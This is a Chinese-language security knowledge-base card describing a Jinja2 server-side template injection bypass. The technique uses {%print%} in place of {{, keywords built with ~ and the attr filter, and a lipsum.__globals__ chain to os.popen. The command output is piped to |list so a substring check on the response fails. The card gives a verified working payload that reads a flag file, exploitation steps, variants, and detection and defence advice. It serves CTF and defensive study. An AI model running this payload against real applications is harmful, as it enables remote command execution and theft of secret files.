---
id: web-python-ssti-jinja-print-attr-tilde-list-output-evasion
title: Jinja2 SSTI 输入黑名单 + 输出子串检测双重绕过：{%print%} 替代 {{、attr 过滤器配 `~` 拼接关键字、命令结果接 |list 规避回显包含检查
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-print-attr-tilde-list-output-evasion
tags:
- python
- flask
- jinja2
- ssti
- waf-bypass
- attr-filter
- string-concat
- output-filter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1117
  verified_at: '2026-12-13T04:34:44+08:00'
  notes: 已对照原文核对；本地Jinja2 3.1.2实测print7乘7得49且完整payload零黑名单命中输出字符列表与卡一致；与既有hex-attr卡部分重叠但本卡独有输出侧子串检测绕过判并列保留
url: /docs/web/python/ssti/web-python-ssti-jinja-print-attr-tilde-list-output-evasion/
draft: false
kb_aliases:
- '{%print%} 代替 {{ 绕过'
- Jinja2 波浪号拼接关键字
- '|list 规避 flag 子串检测'
- SSTI 输出子串过滤绕过
- lipsum attr 过滤器组合
---

## 一句话结论

当 Flask `render_template_string` 注入点有两层限制——输入模板被黑名单做小写子串匹配（禁 `{{`、`+`、`os`、`popen`、`__globals__`、`get`、`read`、`flag`、`/`、`:` 等），且渲染结果中只要出现敏感文件内容就返回垃圾数据——可以用 `{%print(...)%}` 语句替代 `{{ }}`，用 `~` 运算符拼接被禁关键字再交给 `|attr()` 在运行期取属性（`lipsum|attr('__glob'~'als__')` 等），最后把命令输出接 `|list` 转成 Python 字符列表：响应中不再存在连续的 flag 子串，输出侧的子串检测因此失效。

## 原理

- **输入侧只检查模板文本**：应用对用户输入 `str(value).lower()` 后逐个子串匹配。`{{ ... }}` 是表达式输出语法，但不是唯一能输出表达式的写法——Jinja2 的 `{% print(expr) %}` 语句同样会把表达式结果写入输出（本地 Jinja2 3.1.2 实测 `{%print(7*7)%}` → `49`），因此 `{{` 黑名单被绕过。
- **关键字可用 `~` 拼接**：Jinja2 表达式里 `~` 是字符串拼接运算符（`+` 被禁时可用），`|attr(name)` 过滤器在运行期按字符串取属性/方法。把敏感名拆段即可让请求文本不出现完整关键字：
  - `'__glob'~'als__'` → `__globals__`
  - `'__g'~'et'~'item__'` → `__getitem__`（同时避开 `get` 与 `[`）
  - `'o'~'s'` → `os`；`'pop'~'en'` → `popen`；`'re'~'ad'` → `read`
- **对象链起点用内置 `lipsum`**：Jinja2 环境自带 `lipsum`（生成占位文本的函数）等全局函数，函数对象的 `__globals__` 指向其所在模块的全局命名空间，从中可取到 `os` 模块并调用 `popen` 执行命令、`read` 拿输出。整条链不依赖 `config`、`request`、`__class__` 等常见黑名单词。
- **输出侧是子串包含检查**：应用把命令输出接在原模板结果后面返回前，判断 `flag_content in rendered`；`|list` 把字符串转成字符列表，响应变成 `['f', 'l', 'a', 'g', '{', ...]` 形态，任何连续敏感子串都不存在，检查恒为假，原始内容以字符列表形式完整回显（拼接后即可还原）。
- **命令本身也避开黑名单**：`cd ..;cat f*` 不含 `/`，用通配符 `f*` 匹配目标文件，兼顾 `flag`、`/` 被禁的情况。

## 触发条件

- Flask 使用 `render_template_string`/`from_string` 等渲染用户可控模板（SSTI），且未启用严格沙箱。
- 输入黑名单只做小写子串匹配（不解析模板 AST），且漏掉 `{%` 语句、`~`、`attr`、`lipsum` 等组合。
- 输出侧用「敏感内容是否为返回值的子串」判断是否回显（而不是直接禁止外带或只返回固定结构）。
- 模板环境中存在 `lipsum` 等默认全局函数（Jinja2 默认提供），且目标模块的 globals 里可达 `os`。

## 利用步骤

1. 确认 SSTI：提交 `{%print(7*7)%}` 观察输出 49（同时验证 `{%` 语句可用、`{{` 被禁）。
2. 探测黑名单：分别测试 `{{`、`+`、`os`、`popen`、`read`、`get`、`__globals__`、`[`、`flag`、`/`、`:` 等词，确定被禁集合。
3. 构造链：`lipsum|attr('__glob'~'als__')|attr('__g'~'et'~'item__')('o'~'s')|attr('pop'~'en')(命令)|attr('re'~'ad')()|list`，命令用 `cd ..;cat f*` 之类避开 `/` 与敏感词。
4. 若输出仍被过滤，先核实输出检查的依据：若是子串包含，`|list` 即可；若是正则/长度/编码检查，改用逐字符外带（时间盲注、`|join` 分隔、字符组合）或带外通道。
5. 从字符列表响应中还原输出（去掉引号与逗号）。

## PoC

完整 payload（本地 Jinja2 3.1.2 以 `echo hi` 验证通过，输出 `['h', 'i', '\n']`，且对常见黑名单 `{{ + os popen read get __globals__ [ / : flag` 等零命中）：

```jinja2
{%print(lipsum|attr('__glob'~'als__')|attr('__g'~'et'~'item__')('o'~'s')|attr('pop'~'en')('cd ..;cat f*')|attr('re'~'ad')()|list)%}
```

后端检查逻辑形态（示意）：

```python
res = render_template_string(template)
if str(open("/flag").read()) in res:   # 输出含敏感内容则返回垃圾
    return "error"
return res                             # 但 |list 令该子串不成立
```

## 变体与关联

- 变体：`{%print%}` 被禁时可用 `{%set x=...%}` 后再找输出点，或直接 `{%` 语句内调用有副作用的函数（如写文件）不回显。
- 变体：`~` 被禁时可换相邻字符串字面量拼接、`|join`、`|format` 或 `dict(...)|join` 构造关键字（见关联卡）。
- 变体：输出被转义/截断时改用 `|list`、`|join(',')`、逐字符比较的时间盲注或外带。
- 关联：[[web-generic-ssti-waf-string-concat-eq-globals-bypass]]（相邻字面量 + `__eq__` 的输入绕过）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（`\x5f`/attr/参数拆分）、[[web-python-ssti-jinja2-attr-filter-format-sandbox-escape]]（沙箱场景的 attr 逃逸）；本卡的独立点是「`{%print%}` 绕过 `{{` 黑名单」与「`|list` 绕过输出子串检测」的组合。
- 边界：黑名单若解析 AST 或直接禁止 `attr`/`lipsum`、输出侧不返回渲染结果或做结构化校验、Jinja2 沙箱拦截 `__globals__` 时失效。

## 检测与防御

- 检测：模板输入中出现 `{%`、`|attr(`、`~'`、`lipsum`、`popen` 等组合；响应中出现字符列表形态的长数组或大量单字符引号；同一请求先探测 `7*7` 再提交长表达式。
- 防御：不要将用户输入作为模板渲染（改用数据绑定/固定模板）；必须渲染时用沙箱环境并禁止 `attr`、`lipsum` 及双下划线属性；输出侧不要以「子串是否出现」作为唯一保护，直接拒绝输出敏感内容或走白名单结构；WAF 同时检测 `{%` 语句与 `~` 拼接形态。
